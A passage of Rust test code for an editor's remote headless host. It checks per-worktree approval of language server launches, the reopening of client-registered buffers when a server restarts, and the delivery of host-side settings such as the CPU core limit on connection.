        release_channel::init(semver::Version::new(0, 0, 0), cx);
        cx.set_global(db::AppDatabase::test_new());
    });
    server_cx.update(|cx| release_channel::init(semver::Version::new(0, 0, 0), cx));
    server_cx.update(HeadlessProject::init);
    let languages = Arc::new(LanguageRegistry::new(server_cx.executor()));
    let host = server_cx.new(|cx| {
        crate::HeadlessHost::new(
            crate::HeadlessHostState {
                fs: fs.clone(),
                http_client: Arc::new(BlockedHttpClient),
                managed_resources: cx.new(|_| managed_resources::ManagedResourceStore::default()),
                languages: languages.clone(),
                extension_host_proxy: Arc::new(ExtensionHostProxy::new()),
                startup_time: std::time::Instant::now(),
            },
            cx,
        )
    });
    let mut fake_servers = register_fake_server_on_host(&languages, PROJECT_SERVER);

    let mut sessions = Vec::new();
    for worktree_path in [path!("/code/project1"), path!("/code/project2")] {
        let (opts, session, _) = RemoteClient::fake_server(cx, server_cx);
        let headless =
            server_cx.new(|cx| HeadlessProject::new_in_host(host.clone(), session, false, cx));
        let ssh = RemoteClient::connect_mock(opts, cx).await;
        let project = if sessions.is_empty() {
            build_project(ssh, cx)
        } else {
            let client = fake_client(cx);
            connect_project(ssh, client, cx)
        };
        register_rust_on_client(&project, &[PROJECT_SERVER], cx);
        let opened = open_with_language_servers(&project, worktree_path, cx).await;
        sessions.push((project, headless, opened));
    }
    assert!(fake_servers.try_recv().is_err());

    let pending = pending_launches(cx);
    assert_eq!(
        pending.len(),
        2,
        "each session asks about its own worktree: {pending:?}"
    );
    let launch_in = |worktree_path: &str| {
        pending
            .iter()
            .find(|launch| &*launch.worktree_abs_path == Path::new(worktree_path))
            .cloned()
            .expect("a pending launch for the worktree")
    };
    let first = launch_in(path!("/code/project1"));
    let second = launch_in(path!("/code/project2"));

    let approvals = cx.update(ProjectLaunchApprovals::global);
    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&first.key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the session that asked starts its server");
    cx.run_until_parked();
    assert!(runs_language_server(
        &sessions[0].1,
        PROJECT_SERVER,
        server_cx
    ));
    assert!(
        !runs_language_server(&sessions[1].1, PROJECT_SERVER, server_cx),
        "the other session still waits for its own decision"
    );
    assert!(fake_servers.try_recv().is_err());
    assert_eq!(
        pending_launches(cx)
            .into_iter()
            .map(|launch| launch.key)
            .collect::<Vec<_>>(),
        vec![second.key.clone()]
    );

    approvals
        .update(cx, |approvals, cx| {
            approvals.approve_pending(&second.key, cx)
        })
        .await
        .expect("the approval is stored");
    cx.run_until_parked();
    fake_servers
        .next()
        .await
        .expect("the second session starts its server once approved");
    cx.run_until_parked();
    assert!(runs_language_server(
        &sessions[1].1,
        PROJECT_SERVER,
        server_cx
    ));
}

/// The documents `server` was sent didOpen for since the last call, with their
/// text as sent.
fn documents_opened_in(server: &mut lsp::FakeLanguageServer) -> HashSet<(lsp::Uri, String)> {
    let mut opened = HashSet::default();
    while let Some(Some(params)) = futures::FutureExt::now_or_never(
        server.try_receive_notification::<lsp::notification::DidOpenTextDocument>(),
    ) {
        // Windows sends the buffer's line endings.
        opened.insert((
            params.text_document.uri,
            params.text_document.text.replace("\r\n", "\n"),
        ));
    }
    opened
}

// The remote host reopens, in the restarted server, the buffers the client
// registered: it holds a handle for each of them on the client's behalf.
// Buffers the client only opened (a search result it never showed) are not.
#[gpui::test]
async fn test_remote_restart_reopens_the_buffers_the_client_registered(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    cx.update(ProjectLaunchApprovals::approve_everything_for_tests);
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "src": {
                    "held.rs": "fn held() {}",
                    "scrolled_away.rs": "fn scrolled_away() {}",
                    "never_shown.rs": "fn never_shown() {}",
                }
            },
        }),
    )
    .await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    register_rust_on_client(&project, &["rust-analyzer"], cx);
    let mut fake_servers = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("rust-analyzer".into()),
            lsp::ServerCapabilities::default(),
            None,
        )
    });
    cx.run_until_parked();
    let worktree_id = project
        .update(cx, |project, cx| {
            project.languages().add(rust_lang());
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .expect("adding the worktree")
        .0
        .read_with(cx, |worktree, _| worktree.id());
    cx.run_until_parked();

    let (held, _held_handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/held.rs")), cx)
        })
        .await
        .expect("opening held.rs");
    let (scrolled_away, scrolled_away_handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/scrolled_away.rs")), cx)
        })
        .await
        .expect("opening scrolled_away.rs");
    let never_shown = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/never_shown.rs")), cx)
        })
        .await
        .expect("opening never_shown.rs");
    cx.run_until_parked();
    let mut first = fake_servers.next().await.expect("the server starts");
    cx.run_until_parked();
    server_cx.run_until_parked();
    let uri = |abs_path: &str| lsp::Uri::from_file_path(abs_path).expect("an absolute path");
    assert_eq!(
        documents_opened_in(&mut first),
        HashSet::from_iter([
            (
                uri(path!("/code/project1/src/held.rs")),
                "fn held() {}".to_string()
            ),
            (
                uri(path!("/code/project1/src/scrolled_away.rs")),
                "fn scrolled_away() {}".to_string()
            ),
        ])
    );

    held.update(cx, |buffer, cx| {
        buffer.edit([(0..0, "// unsaved\n")], None, cx)
    });
    // The client lets go of its handle, but the remote host keeps the one it
    // took for the client until the client closes the buffer.
    drop(scrolled_away_handle);
    cx.run_until_parked();
    // Clones: a buffer the client drops is closed on the remote host too.
    project.update(cx, |project, cx| {
        project.restart_language_servers_for_buffers(
            vec![never_shown.clone(), scrolled_away.clone(), held.clone()],
            HashSet::default(),
            cx,
        );
    });
    cx.run_until_parked();
    server_cx.run_until_parked();
    // Not awaited: with nothing reopened, no server would start to wait for.
    let mut second = futures::FutureExt::now_or_never(fake_servers.next())
        .flatten()
        .expect("the server restarts for the buffers the client registered");
    cx.run_until_parked();
    server_cx.run_until_parked();
    assert_eq!(
        documents_opened_in(&mut second),
        HashSet::from_iter([
            (
                uri(path!("/code/project1/src/held.rs")),
                "// unsaved\nfn held() {}".to_string()
            ),
            (
                uri(path!("/code/project1/src/scrolled_away.rs")),
                "fn scrolled_away() {}".to_string()
            ),
        ]),
        "the restarted server gets the client's unsaved text, and not the buffer the client never registered"
    );
}

// A setting that only the host acts on, such as `remote.max_cpu_cores`, has to
// reach it with the connection, not with the next unrelated settings change.
#[gpui::test]
async fn test_user_settings_from_before_the_connection_reach_the_host(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = remote_tree("{}".to_string(), server_cx).await;
    cx.update(|cx| {
        let mut settings_store = SettingsStore::test(cx);
        settings_store
            .set_user_settings(&json!({ "remote": { "max_cpu_cores": 3 } }).to_string(), cx)
            .unwrap();
        cx.set_global(settings_store);
    });
    let (_project, _headless) = init_test(&fs, cx, server_cx).await;
    cx.run_until_parked();
    server_cx.run_until_parked();

    let max_cpu_cores =
        server_cx.update(|cx| crate::RemoteHostSettings::get_global(cx).max_cpu_cores);
    assert_eq!(max_cpu_cores, 3);
}
